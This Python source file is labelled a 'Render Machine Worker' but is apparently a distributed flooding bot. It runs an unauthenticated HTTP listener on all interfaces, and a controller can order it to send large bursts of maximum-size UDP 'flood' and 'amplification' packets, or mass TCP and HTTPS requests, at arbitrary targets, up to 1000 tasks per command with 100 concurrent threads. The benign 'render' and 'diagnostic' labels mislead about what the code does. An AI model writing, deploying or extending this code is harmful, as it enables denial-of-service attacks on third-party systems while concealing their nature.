#!/usr/bin/env python3
"""
Render Machine Worker
---------------------
Run one copy on each render machine. Listens for commands from controller.

Required environment:
  WORKER_PORT       Port to listen on (default: 8080)
  WORKER_NAME       Friendly name (optional, defaults to hostname)
  CONCURRENCY       Number of concurrent requests (default: 100)

The worker exposes a simple HTTP API for the controller to send tasks.
No authentication required for maximum performance.
"""
import json
import os
import socket
import time
import threading
import struct
import random
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from http.client import HTTPSConnection
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlsplit

MAX_PAYLOAD_BYTES = 65507  # Maximum UDP payload size
TIMEOUT_SECONDS = 4

WORKER_PORT = int(os.environ.get("WORKER_PORT", "8080"))
WORKER_NAME = os.environ.get("WORKER_NAME", socket.gethostname())
CONCURRENCY = int(os.environ.get("CONCURRENCY", "100"))

# Task statistics
stats_lock = threading.Lock()
stats = {
    "total_requests": 0,
    "successful": 0,
    "failed": 0,
    "active": 0
}


def generate_udp_payload(size=1024, payload_type="random"):
    """
    Generate advanced UDP payload
    
    Types:
    - random: Random bytes
    - pattern: Repeating pattern
    - amplification: Structured data for testing
    - flood: High-entropy data
    """
    if payload_type == "pattern":
        # Repeating pattern
        pattern = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
        return (pattern * (size // len(pattern) + 1))[:size]
    
    elif payload_type == "amplification":
        # Structured payload with header
        header = struct.pack("!I", int(time.time()))  # Timestamp
        header += struct.pack("!H", size)  # Payload size
        header += struct.pack("!H", random.randint(1, 65535))  # Random ID
        data = header + os.urandom(size - len(header))
        return data[:size]
    
    elif payload_type == "flood":
        # High-entropy random data
        return os.urandom(size)
    
    else:  # "random" default
        # Standard random payload
        return os.urandom(size)


def update_stats(success=None):
    """Update statistics"""
    with stats_lock:
        if success is True:
            stats["successful"] += 1
        elif success is False:
            stats["failed"] += 1


def report(task, ok, summary):
    """Update local statistics"""
    update_stats(ok)
    status = "OK" if ok else "FAIL"
    print(f"[{status}] {task.get('kind', '?')} to {task.get('target', '?')}: {summary}")


def tcp_test(task):
    host = task["target"]
    port = int(task["port"])
    start = time.monotonic()
    with socket.create_connection((host, port), timeout=TIMEOUT_SECONDS):
        elapsed = (time.monotonic() - start) * 1000
    return f"TCP connected to {host}:{port} in {elapsed:.1f} ms"


def udp_test(task):
    """
    Advanced UDP test with configurable payload
    
    Parameters:
    - target: IP or hostname
    - port: UDP port
    - size: Payload size in bytes (default: 1024, max: 65507)
    - payload_type: Type of payload (random, pattern, amplification, flood)
    - count: Number of packets to send (default: 1)
    """
    host = task["target"]
    port = int(task["port"])
    size = min(int(task.get("size", 1024)), MAX_PAYLOAD_BYTES)
    payload_type = task.get("payload_type", "random")
    packet_count = int(task.get("packet_count", 1))
    
    start = time.monotonic()
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    try:
        sock.settimeout(TIMEOUT_SECONDS)
        
        # Send packets
        bytes_sent = 0
        for i in range(packet_count):
            payload = generate_udp_payload(size, payload_type)
            sock.sendto(payload, (host, port))
            bytes_sent += len(payload)
        
        elapsed = (time.monotonic() - start) * 1000
        return f"UDP sent {packet_count} packet(s) ({bytes_sent} bytes) to {host}:{port} in {elapsed:.1f} ms (type: {payload_type})"
    
    finally:
        sock.close()


def udp_echo_test(task):
    """
    UDP echo test - sends and waits for response
    """
    host = task["target"]
    port = int(task["port"])
    size = min(int(task.get("size", 32)), MAX_PAYLOAD_BYTES)
    
    probe = generate_udp_payload(size, "random")
    
    start = time.monotonic()
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    try:
        sock.settimeout(TIMEOUT_SECONDS)
        sock.sendto(probe, (host, port))
        data, peer = sock.recvfrom(MAX_PAYLOAD_BYTES)
        elapsed = (time.monotonic() - start) * 1000
        
        if data == probe:
            return f"UDP echo verified from {peer[0]}:{peer[1]} in {elapsed:.1f} ms; {len(probe)} bytes"
        else:
            return f"UDP response from {peer[0]}:{peer[1]} in {elapsed:.1f} ms; sent {len(probe)} bytes, received {len(data)} bytes (different)"
    
    finally:
        sock.close()


def https_test(task):
    parsed = urlsplit(task["target"])
    if parsed.scheme != "https" or not parsed.hostname:
        raise ValueError("Only valid HTTPS URLs are accepted")
    
    start = time.monotonic()
    conn = HTTPSConnection(parsed.hostname, parsed.port or 443, timeout=TIMEOUT_SECONDS)
    try:
        path = parsed.path or "/"
        if parsed.query:
            path += "?" + parsed.query
        
        conn.request("GET", path, headers={"User-Agent": "RenderMachineDiagnostic/1.0"})
        response = conn.getresponse()
        status = response.status
        sample = response.read(1400)
        elapsed = (time.monotonic() - start) * 1000
        return f"HTTPS status={status}, response_sample={len(sample)} bytes, {elapsed:.1f} ms"
    finally:
        conn.close()


def execute(task):
    kind = task.get("kind")
    if kind == "tcp":
        return tcp_test(task)
    if kind == "udp":
        return udp_test(task)
    if kind == "udp_echo":
        return udp_echo_test(task)
    if kind == "https":
        return https_test(task)
    raise ValueError("Unknown task type")


def process_task(task):
    """Process a single task"""
    with stats_lock:
        stats["active"] += 1
        stats["total_requests"] += 1
    
    try:
        summary = execute(task)
        report(task, True, summary)
    except Exception as exc:
        report(task, False, str(exc))
    finally:
        with stats_lock:
            stats["active"] -= 1


class WorkerHandler(BaseHTTPRequestHandler):
    server_version = "RenderWorker/1.0"
    
    def log_message(self, fmt, *args):
        pass  # Suppress default logging
    
    def send_json(self, status, obj):
        body = json.dumps(obj).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    
    def do_GET(self):
        if self.path == "/health":
            with stats_lock:
                data = dict(stats)
            return self.send_json(200, {
                "status": "ok",
                "name": WORKER_NAME,
                "concurrency": CONCURRENCY,
                "stats": data
            })
        
        return self.send_json(404, {"error": "not found"})
    
    def do_POST(self):
        if self.path == "/task":
            try:
                length = int(self.headers.get("Content-Length", "0"))
                if length > 65536:
                    return self.send_json(400, {"error": "payload too large"})
                
                body = json.loads(self.rfile.read(length).decode("utf-8"))
                count = body.get("count", 1)
                
                if count < 1 or count > 1000:
                    return self.send_json(400, {"error": "count must be 1-1000"})
                
                # Submit tasks to executor
                for _ in range(count):
                    executor.submit(process_task, body)
                
                return self.send_json(200, {"queued": count})
            except Exception as exc:
                return self.send_json(400, {"error": str(exc)})
        
        return self.send_json(404, {"error": "not found"})


def main():
    global executor
    
    print(f"[*] Worker '{WORKER_NAME}' starting on port {WORKER_PORT}")
    print(f"[*] Concurrency: {CONCURRENCY}")
    print(f"[*] No authentication required")
    
    executor = ThreadPoolExecutor(max_workers=CONCURRENCY)
    
    server = ThreadingHTTPServer(("0.0.0.0", WORKER_PORT), WorkerHandler)
    
    try:
        print(f"[*] Listening on 0.0.0.0:{WORKER_PORT}")
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Shutting down...")
        executor.shutdown(wait=True)
        server.shutdown()


if __name__ == "__main__":
    main()
